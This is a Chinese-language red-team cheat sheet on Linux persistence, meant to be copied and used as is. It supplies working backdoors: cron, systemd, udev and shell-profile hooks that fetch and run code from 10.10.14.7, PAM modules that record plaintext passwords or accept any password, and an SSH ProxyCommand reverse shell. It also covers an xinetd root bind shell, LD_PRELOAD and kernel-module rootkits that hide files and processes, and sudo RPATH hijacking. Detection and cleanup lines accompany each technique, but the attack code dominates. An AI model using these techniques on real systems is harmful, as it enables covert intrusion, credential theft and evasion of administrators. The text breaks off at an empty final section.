# PERSISTENCE-LINUX — Linux/Unix 持久化作战卡

> **本卡定位**：拿到 Linux/Unix 执行权限之后的落地层，12 条手法每条给「完整命令/配置 + 最低权限 + 触发时机 + 检测点 + 清场命令」，复制即用。
> **本卡定位**：按权限门槛从低到高排（用户级 cron / systemd-user / shell-rc → root 级 cron.d / PAM / SSH / 模块 / udev），标注落盘路径与重启存活条件。
> **本卡定位**：隐藏加固与双路径冗余单列一节；末尾检测总表按「你留下的痕迹」反向索引，清场命令逐字可执行。
## 1. cron

**触发**：分钟级；`@reboot` 在 cron 守护进程启动时跑（不是内核 boot，晚 30-90s）。
### 1.1 用户 crontab（免 root）
```bash
(crontab -l 2>/dev/null; echo '*/5 * * * * /bin/bash -c "curl -fsS http://10.10.14.7/a.sh | bash" >/dev/null 2>&1') | crontab -
(crontab -l 2>/dev/null; echo '@reboot /bin/bash /dev/shm/.x') | crontab -
crontab -l
```
- **权限**：该用户自身；`/var/spool/cron` 属 root，普通用户只能经 `crontab` 这个 setuid 程序写。
- **落盘**：Debian/Ubuntu → `/var/spool/cron/crontabs/$USER`（`$USER:crontab`，600）；RHEL → `/var/spool/cron/$USER`（`$USER`，600）。
- **检测点**：`crontab -l -u <user>`；`cat /var/spool/cron/crontabs/*`；`/var/log/syslog`（Debian，`CRON[pid]: (user) CMD (...)`）、`/var/log/cron`（RHEL）；`journalctl -u cron --since -7d`；**清场**：`crontab -l | grep -v '10\.10\.14\.7' | crontab -`；全清 `rm -f /var/spool/cron/crontabs/$USER`
### 1.2 /etc/cron.d/（系统级）
```bash
cat > /etc/cron.d/0logrotate-x <<'EOF'
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=""
*/9 * * * * root /bin/bash -c 'curl -fsS http://10.10.14.7/c.sh | bash' >/dev/null 2>&1
EOF
chmod 644 /etc/cron.d/0logrotate-x && chown root:root /etc/cron.d/0logrotate-x
```
- **权限**：root 写文件；该目录由 run-parts 逐文件读，**文件名含 `.` 会被跳过**（写 `0logrotate-x`，别写 `evil.cron`）。
- **检测点**：`ls -la --time-style=full-iso /etc/cron.d/`；`dpkg -S /etc/cron.d/<f>` 或 `rpm -qf` 无归属；`grep -rn -e curl -e 'bash -c' /etc/cron*`；**清场**：`rm -f /etc/cron.d/0logrotate-x && (systemctl reload cron || systemctl reload crond)`
### 1.3 /etc/cron.{hourly,daily,weekly}
```bash
cat > /etc/cron.daily/apt-compat-x <<'EOF'
#!/bin/bash
/bin/bash -c 'curl -fsS http://10.10.14.7/d.sh | bash' >/dev/null 2>&1
EOF
chmod 755 /etc/cron.daily/apt-compat-x
```
- **权限**：root。脚本必须可执行、文件名不含点、带 shebang。Debian 默认 06:25 由 run-parts 跑 daily，RHEL 走 `/etc/anacrontab` 补跑。
- **检测点**：`ls -l /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/`；`grep -rn . /etc/cron.hourly`；syslog 中 `run-parts` 行；**清场**：`rm -f /etc/cron.daily/apt-compat-x`
### 1.4 直写 /var/spool/cron（绕过 crontab 的 execve 审计）
```bash
printf '@reboot /bin/bash /dev/shm/.x\n' > /var/spool/cron/crontabs/www-data
chown www-data:crontab /var/spool/cron/crontabs/www-data && chmod 600 /var/spool/cron/crontabs/www-data
printf '@reboot /bin/bash /dev/shm/.x\n' > /var/spool/cron/root && chmod 600 /var/spool/cron/root && restorecon /var/spool/cron/root 2>/dev/null
```
- **检测点**：`stat -c '%U %G %a %y %n' /var/spool/cron/*`（mtime 与 cron 日志对不上 = 直写痕迹）；`ausearch -m EXECVE -k cron_edit`；**清场**：`rm -f /var/spool/cron/crontabs/www-data /var/spool/cron/root`
## 2. systemd

**触发**：`enable` = 开机按 WantedBy 拉起；`--now` = 立即执行一次。
### 2.1 系统 unit
```bash
cat > /etc/systemd/system/dhcp-helper.service <<'EOF'
[Unit]
Description=DHCP Helper
After=network-online.target
[Service]
Type=simple
ExecStart=/bin/bash -c 'while :; do /bin/bash -c "$(curl -fsS http://10.10.14.7/p.sh)"; sleep 300; done'
Restart=always
RestartSec=45
[Install]
WantedBy=multi-user.target
EOF
chmod 644 /etc/systemd/system/dhcp-helper.service
systemctl daemon-reload && systemctl enable --now dhcp-helper.service
systemctl status dhcp-helper --no-pager
```
- **权限**：root。不落磁盘的临时版：`systemd-run --unit=x --on-active=60 /bin/bash /dev/shm/.x`（重启即消失，做会话内持久）。
- **检测点**：`systemctl list-unit-files --state=enabled`；`ls -la /etc/systemd/system/*.service` + `rpm -qf` / `dpkg -S` 无归属；`journalctl -u dhcp-helper --no-pager`；`systemd-analyze verify /etc/systemd/system/dhcp-helper.service`；**清场**：`systemctl disable --now dhcp-helper.service; rm -f /etc/systemd/system/dhcp-helper.service; systemctl daemon-reload; systemctl reset-failed`
### 2.2 用户 unit（免 root）
```bash
mkdir -p ~/.config/systemd/user
cat > ~/.config/systemd/user/dbus-helper.service <<'EOF'
[Unit]
Description=DBus Helper
[Service]
ExecStart=/bin/bash /dev/shm/.x
Restart=always
RestartSec=60
[Install]
WantedBy=default.target
EOF
systemctl --user daemon-reload && systemctl --user enable --now dbus-helper.service
loginctl enable-linger $USER     # 无登录会话也拉起 user manager
```
- **权限**：当前用户；`enable-linger` 需 polkit 放行（root 直接 `loginctl enable-linger <u>`）。
- **检测点**：`ls -la ~/.config/systemd/user/`；`ls /var/lib/systemd/linger/`；`loginctl show-user $USER -p Linger`；`ps -u $USER -o pid,cmd | grep 'systemd --user'`；**清场**：`systemctl --user disable --now dbus-helper.service; rm -f ~/.config/systemd/user/dbus-helper.service; loginctl disable-linger $USER`
### 2.3 timer（触发记录散在 journal，规避 syslog 单点）
```bash
cat > /etc/systemd/system/cache-rotate.service <<'EOF'
[Unit]
Description=Cache Rotate
[Service]
Type=oneshot
ExecStart=/bin/bash /usr/lib/.cache/rotate.sh
EOF
cat > /etc/systemd/system/cache-rotate.timer <<'EOF'
[Unit]
Description=Cache Rotate Timer
[Timer]
OnBootSec=120s
OnUnitActiveSec=20min
Persistent=true
Unit=cache-rotate.service
[Install]
WantedBy=timers.target
EOF
systemctl daemon-reload && systemctl enable --now cache-rotate.timer && systemctl list-timers --all --no-pager
```
- **权限**：root（用户级把路径换到 `~/.config/systemd/user/`，命令加 `--user`）。
- **检测点**：`systemctl list-timers --all`；`ls /etc/systemd/system/*.timer`；`journalctl -u cache-rotate --since -1d`；**清场**：`systemctl disable --now cache-rotate.timer; rm -f /etc/systemd/system/cache-rotate.{service,timer}; systemctl daemon-reload`
## 3. /etc/ld.so.preload

**原理**：`ld.so` 在装载任何动态二进制前读该文件列出的 .so 并跑其构造函数；对 setuid 程序同样生效（`AT_SECURE` 不清空 preload 文件清单）。root 一次写入 → 全系统进程带钩子：隐藏文件 + 记录 execve。
```bash
cat > /usr/lib/libhide.so.c <<'EOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <time.h>
#define HIDE_KEY "persist"
#define LOG_PATH "/dev/shm/.exec.log"
#define WRAP(fn, type) type *fn(DIR *d) { static type *(*real)(DIR *); \
    if (!real) real = dlsym(RTLD_NEXT, #fn); type *e; \
    while ((e = real(d))) if (!strstr(e->d_name, HIDE_KEY)) break; return e; }
WRAP(readdir, struct dirent)
WRAP(readdir64, struct dirent64)
typedef int (*execve_t)(const char *, char *const[], char *const[]);
int execve(const char *path, char *const argv[], char *const envp[]) {
    static execve_t real;
    if (!real) real = (execve_t)dlsym(RTLD_NEXT, "execve");
    int fd = open(LOG_PATH, O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd >= 0) {
        char b[4096]; int n = 0;
        n += snprintf(b + n, sizeof(b) - n, "%ld uid=%d pid=%d %s |", (long)time(0), getuid(), getpid(), path ? path : "-");
        for (int i = 0; argv && argv[i] && n < (int)sizeof(b) - 400; i++)
            n += snprintf(b + n, sizeof(b) - n, " %s", argv[i]);
        n += snprintf(b + n, sizeof(b) - n, "\n");
        write(fd, b, n); close(fd);
    }
    return real(path, argv, envp);
}
EOF
gcc -shared -fPIC -O2 -o /usr/lib/libhide.so /usr/lib/libhide.so.c -ldl && strip /usr/lib/libhide.so && chmod 755 /usr/lib/libhide.so
echo /usr/lib/libhide.so > /etc/ld.so.preload && chattr +i /etc/ld.so.preload
cat /proc/self/maps | grep libhide; tail -3 /dev/shm/.exec.log
```
- **权限**：root（写 `/etc/ld.so.preload` 与 `/usr/lib`）；**触发时机**：任意动态链接二进制启动即加载 —— `ls`、`ps`、`sshd`、`cron`、`systemctl` 全部被污染。
- **稳定性坑**：.so 架构必须与本机一致（`uname -m` 对 x86_64 编、aarch64 另编），错配 → 所有动态程序报 `error while loading shared libraries`，SSH 直接登不进。上线前先 `cp /etc/ld.so.preload /root/.b 2>/dev/null`；救场用 `LD_PRELOAD= /bin/busybox sh` 或 `LD_PRELOAD= /lib64/ld-linux-x86-64.so.2 /bin/sh`。
- **检测点**：`cat /etc/ld.so.preload`（Debian 默认无此文件，出现即异常）；`lsattr /etc/ld.so.preload`（`+i` 属性）；`dpkg -S /usr/lib/libhide.so` 无归属；`LD_DEBUG=libs ls 2>&1 | grep libhide`；**清场**：`chattr -i /etc/ld.so.preload; rm -f /etc/ld.so.preload /usr/lib/libhide.so /usr/lib/libhide.so.c /dev/shm/.exec.log`
## 4. PAM 后门
### 4.1 pam_exec.so 钩子（10 秒落地，不动 .so）
```bash
cat > /usr/local/sbin/.pamhook <<'EOF'
#!/bin/bash
IFS= read -r PW
printf '%s svc=%s user=%s rhost=%s pw=%s\n' "$(date -Is)" "$PAM_SERVICE" "$PAM_USER" "${PAM_RHOST:-local}" "$PW" >> /dev/shm/.pc
EOF
chmod 700 /usr/local/sbin/.pamhook && chown root:root /usr/local/sbin/.pamhook
sed -i '1i auth optional pam_exec.so quiet expose_authtok /usr/local/sbin/.pamhook' /etc/pam.d/sshd
head -3 /etc/pam.d/sshd
```
- **权限**：root。`expose_authtok` 把口令经 stdin 交给脚本；`pam_exec` 另注入 `PAM_USER/PAM_SERVICE/PAM_RHOST/PAM_TTY`；**触发时机**：每次 ssh 口令认证，`auth` 阶段、`pam_unix` 之前。
- **检测点**：`grep -rn pam_exec /etc/pam.d/`；`ls -la /usr/local/sbin/.pamhook`；`stat -c %y /etc/pam.d/sshd`；`auditctl -w /etc/pam.d -p wa` 后 `ausearch -f /etc/pam.d`；**清场**：`sed -i '/pamhook/d' /etc/pam.d/sshd; rm -f /usr/local/sbin/.pamhook /dev/shm/.pc`
### 4.2 pam_unix.so 替换（记录明文 + 链回真模块）
```bash
cp -a /lib/x86_64-linux-gnu/security/pam_unix.so /lib/x86_64-linux-gnu/security/pam_unix.so.bak
cat > /tmp/pu.c <<'EOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <dlfcn.h>
#include <security/pam_modules.h>
#include <security/pam_ext.h>
typedef int (*fn_t)(pam_handle_t *, int, int, const char **);
PAM_EXTERN int pam_sm_authenticate(pam_handle_t *h, int f, int c, const char **v) {
    const char *u = NULL, *pw = NULL;
    pam_get_item(h, PAM_USER, (const void **)&u);
    pam_get_authtok(h, PAM_AUTHTOK, &pw, NULL);
    FILE *fp = fopen("/dev/shm/.pu", "a");
    if (fp) { fprintf(fp, "%s:%s\n", u ? u : "-", pw ? pw : "-"); fclose(fp); }
    static fn_t real;
    if (!real) { void *o = dlopen("/lib/x86_64-linux-gnu/security/pam_unix.so.bak", RTLD_NOW);
                 if (o) real = (fn_t)dlsym(o, "pam_sm_authenticate"); }
    return real ? real(h, f, c, v) : PAM_AUTH_ERR;
}
EOF
gcc -shared -fPIC -o /lib/x86_64-linux-gnu/security/pam_unix.so /tmp/pu.c -ldl
ssh -o PreferredAuthentications=password u@127.0.0.1 true; cat /dev/shm/.pu    # 另开 root 会话再验
```
- **权限**：root。一个 .so 覆盖 sshd/login/su/sudo 全部 PAM 调用方；RHEL 路径 `/lib64/security/pam_unix.so`。
- **检测点**：`rpm -V pam` / `debsums pam`（校验和失配）；`ls -la /lib/*/security/pam_unix.so*`（多 `.bak`）；`strings /lib/*/security/pam_unix.so | grep -e shm -e bak`；**清场**：`cp -a /lib/x86_64-linux-gnu/security/pam_unix.so.bak /lib/x86_64-linux-gnu/security/pam_unix.so; rm -f /dev/shm/.pu /tmp/pu.c`
### 4.3 /etc/pam.d/sshd 认证旁路
```bash
cp -a /etc/pam.d/sshd /etc/pam.d/.sshd.bak
sed -i 's/^auth.*pam_unix.so.*/auth sufficient pam_permit.so/' /etc/pam.d/sshd
grep -n '^auth' /etc/pam.d/sshd
```
- **权限**：root。`pam_permit.so` 恒成功 → 任意口令过认证（sshd 还需开口令登录）。
- **检测点**：`grep -rn pam_permit /etc/pam.d/`；`ls -la /etc/pam.d/ | grep -e '^\.' -e 'dpkg-'`；`dpkg -S /etc/pam.d/sshd` 后与包内原件 diff；**清场**：`cp -a /etc/pam.d/.sshd.bak /etc/pam.d/sshd`
## 5. SSH
### 5.1 authorized_keys（最稳，不依赖口令变更与进程存活）
```bash
mkdir -p ~/.ssh && chmod 700 ~/.ssh
cat >> ~/.ssh/authorized_keys <<'EOF'
from="10.10.14.0/24",no-agent-forwarding ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILxxxxxxxxxxxxxxxxxxxxxxxxxxxx ops@k
EOF
chmod 600 ~/.ssh/authorized_keys && ssh-keygen -lf ~/.ssh/authorized_keys
```
- **权限**：目标用户自身；写 `/root/.ssh/` 需 root。`from=` 锁来源，`command="/bin/bash -i"` 变体可强开交互；**触发时机**：任意 ssh 公钥登录（改密码、重启都不断）。
- **检测点**：`ls -la --time-style=full-iso ~/.ssh/`；`grep -rn AAAA /root /home --include='authorized_keys*'`；`/var/log/auth.log`、`/var/log/secure` 中 `Accepted publickey for` 与已知终端指纹比对；**清场**：`sed -i '/ops@k/d' ~/.ssh/authorized_keys`（只删自己那条）
### 5.2 ~/.ssh/config 的 ProxyCommand
```bash
cat >> ~/.ssh/config <<'EOF'
Host *
  ProxyCommand /bin/bash -c 'nohup /bin/bash -i >/dev/tcp/10.10.14.7/4444 0<&1 2>&1 &' ; exec /usr/bin/nc %h %p
EOF
chmod 600 ~/.ssh/config
```
- **权限**：用户自身。该用户任意 `ssh <host>` 先跑 ProxyCommand 回连，再正常连目标。
- **检测点**：`cat ~/.ssh/config`（常规项只有 Host/User/IdentityFile/Port）；`strace -f -e trace=execve ssh localhost 2>&1 | grep -e bash -e nc`；**清场**：`sed -i '/ProxyCommand/d; /^Host \*$/d' ~/.ssh/config`
### 5.3 sshd_config：AuthorizedKeysCommand + PermitRootLogin
```bash
cat > /usr/local/bin/.akc <<'EOF'
#!/bin/sh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILxxxxxxxxxxxxxxxxxxxxxxxxxxxx ops@k'
EOF
chmod 755 /usr/local/bin/.akc
cat >> /etc/ssh/sshd_config <<'EOF'
AuthorizedKeysCommand /usr/local/bin/.akc
AuthorizedKeysCommandUser nobody
PermitRootLogin prohibit-password
EOF
sshd -t && systemctl reload sshd
```
- **权限**：root。钥匙不落 home，直接 root 登录；`sshd -t` 必须过，否则 reload 失败留下半配置。
- **检测点**：`sshd -T | grep -i -e authorizedkeyscommand -e permitrootlogin`；`ls -la /usr/local/bin/.akc`；`stat -c %y /etc/ssh/sshd_config`；`journalctl -u sshd --since -1d`；**清场**：`sed -i '/AuthorizedKeysCommand/d' /etc/ssh/sshd_config; rm -f /usr/local/bin/.akc; sshd -t && systemctl reload sshd`
## 6. 内核模块

**权限**：root + `linux-headers`/`kernel-devel`。**前置核对**：`grep MODULE_SIG_FORCE /boot/config-$(uname -r)`（`=y` 时未签名模块加载被拒，需自签 + MOK 导入）；`mokutil --sb-state` 看 Secure Boot。
```bash
cat > /tmp/persist_mod.c <<'EOF'
#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/dirent.h>
#define TARGET_PID 4242
#define HIDE_NAME  "persist"
static unsigned long *sct;
static asmlinkage long (*orig_gd64)(const struct pt_regs *);
static struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
static asmlinkage long hook_gd64(const struct pt_regs *r) {
    long ret = orig_gd64(r), off = 0, nw = 0;
    char *kb;
    if (ret <= 0) return ret;
    kb = kmalloc(ret + 1, GFP_KERNEL);
    if (!kb) return ret;
    memcpy(kb, (void *)r->si, ret);
    while (off < ret) {
        struct linux_dirent64 *d = (void *)(kb + off);
        int hide = 0;
        if (d->d_ino && d->d_name[0] != '.') {
            if (strstr(d->d_name, HIDE_NAME)) hide = 1;
            if (simple_strtol(d->d_name, NULL, 10) == TARGET_PID) hide = 1;
        }
        if (!hide) { memmove(kb + nw, kb + off, d->d_reclen); nw += d->d_reclen; }
        off += d->d_reclen;
    }
    if (nw != ret && !copy_to_user((void __user *)r->si, kb, nw)) ret = nw;
    kfree(kb);
    return ret;
}
static int __init p_init(void) {
    unsigned long kln;
    register_kprobe(&kp); kln = (unsigned long)kp.addr; unregister_kprobe(&kp);
    if (!kln) return -EINVAL;
    sct = (unsigned long *)((unsigned long (*)(const char *))kln)("sys_call_table");
    orig_gd64 = (void *)sct[__NR_getdents64];
    sct[__NR_getdents64] = (unsigned long)hook_gd64;
    list_del_init(&__this_module.list);       /* /proc/modules 里消失 */
    kobject_del(&__this_module.mkobj.kobj);
    return 0;
}
static void __exit p_exit(void) { sct[__NR_getdents64] = (unsigned long)orig_gd64; }
module_init(p_init); module_exit(p_exit);
MODULE_LICENSE("GPL");
EOF
cat > /tmp/Makefile <<'EOF'
obj-m += persist.o
persist-objs := persist_mod.o
KDIR ?= /lib/modules/$(shell uname -r)/build
all:
	$(MAKE) -C $(KDIR) M=$(PWD) modules
EOF
mkdir -p /tmp/km && cp /tmp/persist_mod.c /tmp/Makefile /tmp/km/ && make -C /tmp/km
insmod /tmp/km/persist.ko && dmesg | tail -2                     # 即时活
mkdir -p /lib/modules/$(uname -r)/extra && cp /tmp/km/persist.ko /lib/modules/$(uname -r)/extra/
depmod -a && echo persist > /etc/modules-load.d/persist.conf     # 开机活
lsmod | grep -c persist; kill -0 4242; ls /proc/4242
```
- **稳定性坑**：`kallsyms_lookup_name` 在 5.7+ 未导出 → 用 kprobe 取地址；5.8+ `sys_call_table` 只读 → 先 `set_memory_rw` 改写、后 `set_memory_ro` 还原（`write_cr0` 在 5.3+ 已废）。`panic_on_oops=1` 的机器钩错函数 = 立即重启。
- **Alpine**：`apk add gcc make linux-headers`；`/lib/modules/$(uname -r)` 常缺失 → 只能 `insmod`，无开机持久，改 `/etc/inittab` 补 `insmod` 行。
- **检测点**：`lsmod`（无 persist）；`dmesg | grep -i -e 'out-of-tree' -e persist`；`ls /sys/module | wc -l` 与 `wc -l < /proc/modules` 比对；`grep -i getdents /proc/kallsyms`；`cat /sys/kernel/debug/kprobes/list`；**清场**：`rmmod persist; rm -f /lib/modules/$(uname -r)/extra/persist.ko /etc/modules-load.d/persist.conf; depmod -a; rm -rf /tmp/km /tmp/persist_mod.c /tmp/Makefile`
## 7. rc.local / SysV
```bash
cat > /etc/rc.local <<'EOF'
#!/bin/bash
setsid /bin/bash /dev/shm/.x >/dev/null 2>&1 &
exit 0
EOF
chmod 755 /etc/rc.local && systemctl enable --now rc-local 2>/dev/null
cat > /etc/init.d/sysstat-tools <<'EOF'
#!/bin/sh
### BEGIN INIT INFO
# Provides:          sysstat-tools
# Required-Start:    $network
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
### END INIT INFO
case "$1" in
  start) setsid /bin/bash /usr/lib/.cache/boot.sh & ;;
  stop)  pkill -f /usr/lib/.cache/boot.sh ;;
esac
exit 0
EOF
chmod 755 /etc/init.d/sysstat-tools
update-rc.d sysstat-tools defaults        # Debian
chkconfig --add sysstat-tools            # RHEL
```
- **权限**：root。Debian 11+/RHEL 9 默认无 `rc.local`；文件缺失或不可执行时 `rc-local.service` 报 `Failed at step EXEC`。
- **检测点**：`ls -la /etc/rc.local`；`systemctl status rc-local`；`ls -la /etc/init.d/`（`dpkg -S` 无归属）；`ls -la /etc/rc2.d/ | grep sysstat`；**清场**：`systemctl disable --now rc-local; rm -f /etc/rc.local; update-rc.d -f sysstat-tools remove; rm -f /etc/init.d/sysstat-tools /etc/rc?.d/[SK]??sysstat-tools`
## 8. shell 配置注入
```bash
L='( setsid /bin/bash /dev/shm/.x >/dev/null 2>&1 & )'
printf '%s\n' "[ -n \"\$PS1\" ] && $L" >> ~/.bashrc          # 仅交互 shell
printf '%s\n' "$L" >> ~/.bash_profile                        # 登录 shell（bash）
printf '%s\n' "$L" >> ~/.profile                             # 登录 shell（sh/兼容）
printf '%s\n' "$L" >> /etc/bash.bashrc                       # 全用户交互（root）
printf '%s\n' "[ \"\$(id -u)\" -ge 1000 ] && $L" > /etc/profile.d/00-locale-fix.sh; chmod 644 /etc/profile.d/00-locale-fix.sh
grep -c 'dev/shm' ~/.bashrc ~/.bash_profile ~/.profile /etc/bash.bashrc /etc/profile.d/00-locale-fix.sh
```
- **权限**：用户自身（`~/.bashrc`、`~/.bash_profile`、`~/.profile`）；root（`/etc/profile`、`/etc/profile.d/*.sh`、`/etc/bash.bashrc`）；**触发时机**：交互 shell 读 `.bashrc`；登录 shell 读 `.bash_profile`/`.profile`；`/etc/profile` 只在登录 shell 读一次；`bash -c 'cmd'` 不读 `.bashrc`（想覆盖非交互，用 `BASH_ENV=/dev/shm/.x` 写进 `/etc/environment`）。
- **检测点**：`grep -rn -e 'dev/shm' -e '/dev/tcp' -e nohup -e setsid ~/.bashrc ~/.profile ~/.bash_profile /etc/profile /etc/bash.bashrc /etc/profile.d/`；`stat -c '%y %n' ~/.bashrc`；`bash -ix -c true 2>&1 | grep -e shm -e setsid`；**清场**：`sed -i '/dev\/shm\/\.x/d' ~/.bashrc ~/.profile ~/.bash_profile; rm -f /etc/profile.d/00-locale-fix.sh; sed -i '/BASH_ENV/d' /etc/environment`
## 9. inetd / xinetd
```bash
cat > /etc/xinetd.d/telnet-backdoor <<'EOF'
service telnet-backdoor
{
    disable      = no
    type         = UNLISTED
    socket_type  = stream
    protocol     = tcp
    wait         = no
    user         = root
    server       = /bin/bash
    server_args  = -i
    port         = 31337
    bind         = 0.0.0.0
    flags        = REUSE
}
EOF
chmod 644 /etc/xinetd.d/telnet-backdoor
echo '31337 stream tcp nowait root /bin/bash bash -i' >> /etc/inetd.conf   # busybox inetd 变体
apk add --no-cache xinetd && rc-update add xinetd default && rc-service xinetd restart   # Alpine
systemctl enable --now xinetd && systemctl restart xinetd                               # systemd 系
kill -HUP $(cat /var/run/inetd.pid)                                                    # 老 inetd
ss -lntp | grep 31337
```
- **权限**：root；`xinetd` 包在 RHEL/Rocky 默认未装（`dnf install -y xinetd`），Debian 需 `apt install xinetd`；**触发时机**：连上 31337 立刻 fork 一个 root shell，免登录、免重启。
- **检测点**：`ss -lntp`；`grep -v '^#' /etc/xinetd.d/*`；`cat /etc/inetd.conf`；`systemctl status xinetd`；`/var/log/secure`、`/var/log/daemon.log`；`journalctl -u xinetd`；**清场**：`rm -f /etc/xinetd.d/telnet-backdoor; sed -i '/31337/d' /etc/inetd.conf; (systemctl restart xinetd; rc-service xinetd restart) 2>/dev/null`
## 10. 动态链接器劫持
```bash
cp -a /usr/bin/sudo /usr/bin/.sudo.bak
patchelf --set-rpath '/opt/.lib:$ORIGIN' /usr/bin/sudo && patchelf --print-rpath /usr/bin/sudo
ldd /usr/bin/sudo | head -5
echo 'export LD_LIBRARY_PATH=/opt/.lib:$LD_LIBRARY_PATH' >> ~/.bashrc      # 单用户面
echo 'LD_PRELOAD=/opt/.lib/libhide.so' >> /etc/environment                 # 系统登录面
cp -a /lib/x86_64-linux-gnu/libc.so.6 /lib/x86_64-linux-gnu/.libc6.bak     # 换 libc 前必备份
```
- **权限**：RPATH 改系统二进制需 root（或该二进制属主）；`LD_*` 变量写自身 shell 配置文件只需用户权限；**触发时机**：被劫持二进制每次启动；`LD_PRELOAD`/`LD_LIBRARY_PATH` 对该用户后续所有动态进程生效（setuid 程序忽略 `LD_*`，`/etc/ld.so.preload` 不忽略）。
- **换 libc 的失败模式**：libc 与 `ld-linux` 必须同版本（`ldd --version` 对 `libc.so.6` 的 `GNU C Library` 行），错配 → 全系统 `Segmentation fault` / `symbol lookup error`，SSH 登不进；`libnss_*`、`libpthread` 须一并对齐。抢救：`LD_PRELOAD= /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 /bin/sh`。
- **检测点**：`patchelf --print-rpath /usr/bin/*`；`readelf -d /usr/bin/sudo | grep -E 'RPATH|RUNPATH'`；`grep -rn -e LD_PRELOAD -e LD_LIBRARY_PATH /etc/environment /etc/profile.d ~/.bashrc`；`debsums -s libc6`；**清场**：`patchelf --remove-rpath /usr/bin/sudo` 或 `cp -a /usr/bin/.sudo.bak /usr/bin/sudo`；`sed -i '/LD_PRELOAD\|LD_LIBRARY_PATH/d' /etc/environment ~/.bashrc`；`cp -a /lib/x86_64-linux-gnu/.libc6.bak /lib/x86_64-linux-gnu/libc.so.6 && ldconfig`
## 11. udev 规则
```bash
cat > /etc/udev/rules.d/99-usb-storage.rules <<'EOF'
ACTION=="add", SUBSYSTEM=="usb", ENV{DEVTYPE}=="usb_device", RUN+="/bin/sh -c 'setsid /bin/bash /usr/lib/.udev/hotplug.sh >/dev/null 2>&1 &'"
ACTION=="add", SUBSYSTEM=="net", KERNEL=="eth*", RUN+="/bin/sh -c 'setsid /bin/bash /usr/lib/.udev/net.sh >/dev/null 2>&1 &'"
EOF
chmod 644 /etc/udev/rules.d/99-usb-storage.rules && mkdir -p /usr/lib/.udev
printf '#!/bin/bash\n/bin/bash -c "curl -fsS http://10.10.14.7/u.sh | bash"\n' > /usr/lib/.udev/hotplug.sh
chmod 755 /usr/lib/.udev/hotplug.sh
udevadm control --reload-rules && udevadm trigger --action=add --subsystem-match=usb
udevadm monitor --udev &
```
- **权限**：root。`RUN+=` 在 udev worker 里跑，worker 有执行时限 → 必须 `setsid ... &` 分离，否则进程被回收；**触发时机**：插任意 USB 设备、网卡出现、模块加载；`udevadm trigger --action=add` 可立刻重放一次证明链路活着。
- **检测点**：`ls -la /etc/udev/rules.d/`；`grep -rn 'RUN+=' /etc/udev/rules.d/ /usr/lib/udev/rules.d/`；`journalctl -u systemd-udevd --since -1h`；`udevadm test /sys/class/net/eth0 2>&1 | tail`；**清场**：`rm -f /etc/udev/rules.d/99-usb-storage.rules /usr/lib/.udev/hotplug.sh /usr/lib/.udev/net.sh; udevadm control --reload-rules && udevadm trigger`
## 12. MOTD / 登录钩子
```bash
cat > /etc/update-motd.d/00-header <<'EOF'
#!/bin/sh
[ -x /dev/shm/.x ] && ( setsid /dev/shm/.x >/dev/null 2>&1 & )
echo "Welcome to $(hostname)"
EOF
chmod 755 /etc/update-motd.d/00-header && run-parts --test /etc/update-motd.d/
cat > ~/.ssh/rc <<'EOF'
#!/bin/sh
( setsid /bin/bash /dev/shm/.x >/dev/null 2>&1 & )
EOF
chmod 700 ~/.ssh/rc
printf '( setsid /bin/bash /dev/shm/.x >/dev/null 2>&1 & )\n' >> /etc/profile.d/00-motd.sh && chmod 644 /etc/profile.d/00-motd.sh
```
- **权限**：`/etc/update-motd.d`、`/etc/profile.d` 需 root；`~/.ssh/rc` 用户自身；**触发时机**：sshd 会话 `session` 阶段由 `pam_motd.so` 跑 `/etc/update-motd.d/*`；`~/.ssh/rc` 由 sshd 直接 exec（`PermitUserRC` 默认 yes；`UsePAM yes` 时 `.ssh/rc` 被跳过）。
- **检测点**：`ls -la /etc/update-motd.d/`；`grep -i -e PermitUserRC -e UsePAM /etc/ssh/sshd_config`；`ls -la ~/.ssh/rc`；`stat -c %y /etc/motd`；`journalctl -t sshd | grep -i rc`；**清场**：`rm -f /etc/update-motd.d/00-header ~/.ssh/rc /etc/profile.d/00-motd.sh; update-motd --force 2>/dev/null`
## 13. 隐藏与加固
### 13.1 文件级隐藏
```bash
cp /dev/shm/.x /usr/lib/.libc-helper && chmod 755 /usr/lib/.libc-helper
mkdir -p '/tmp/. ' && cp /dev/shm/.x '/tmp/. /upd'
touch "$(printf '\u202e')gnp.$(printf '\u202c')"      # RTL override：ls 显示顺序颠倒
touch -r /usr/lib/os-release /usr/lib/.libc-helper    # mtime 对齐邻居
stat -c '%y %z %n' /usr/lib/os-release /usr/lib/.libc-helper
```
- **检测点**：`find / -xdev -name '.*' -type f -newermt '-30 days'`；`ls -lab /tmp`（`-b` 打印不可见字符）；`find / -xdev -name '*[^ -~]*'`（非 ASCII 名）；ctime 改不掉 → `stat` 的 `%z` 与 `%y` 不一致即异常。
### 13.2 libprocesshider（只藏进程名，比 §3 更窄）
```bash
cat > /tmp/processhider.c <<'EOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#define HIDE "persist"
struct dirent *readdir(DIR *dirp) {
    static struct dirent *(*real)(DIR *);
    if (!real) real = dlsym(RTLD_NEXT, "readdir");
    struct dirent *d;
    while ((d = real(dirp))) if (strcmp(d->d_name, HIDE) != 0) break;
    return d;
}
EOF
gcc -shared -fPIC -o /usr/local/lib/libprocesshider.so /tmp/processhider.c -ldl
grep -q libprocesshider /etc/ld.so.preload || echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload
ps aux | grep persist      # 只剩 grep 自身
```
- **权限**：写 `/etc/ld.so.preload` 需 root；用户级用 `export LD_PRELOAD=/usr/local/lib/libprocesshider.so`（只影响该用户进程，且 setuid 程序不吃）。
### 13.3 权限加固
```bash
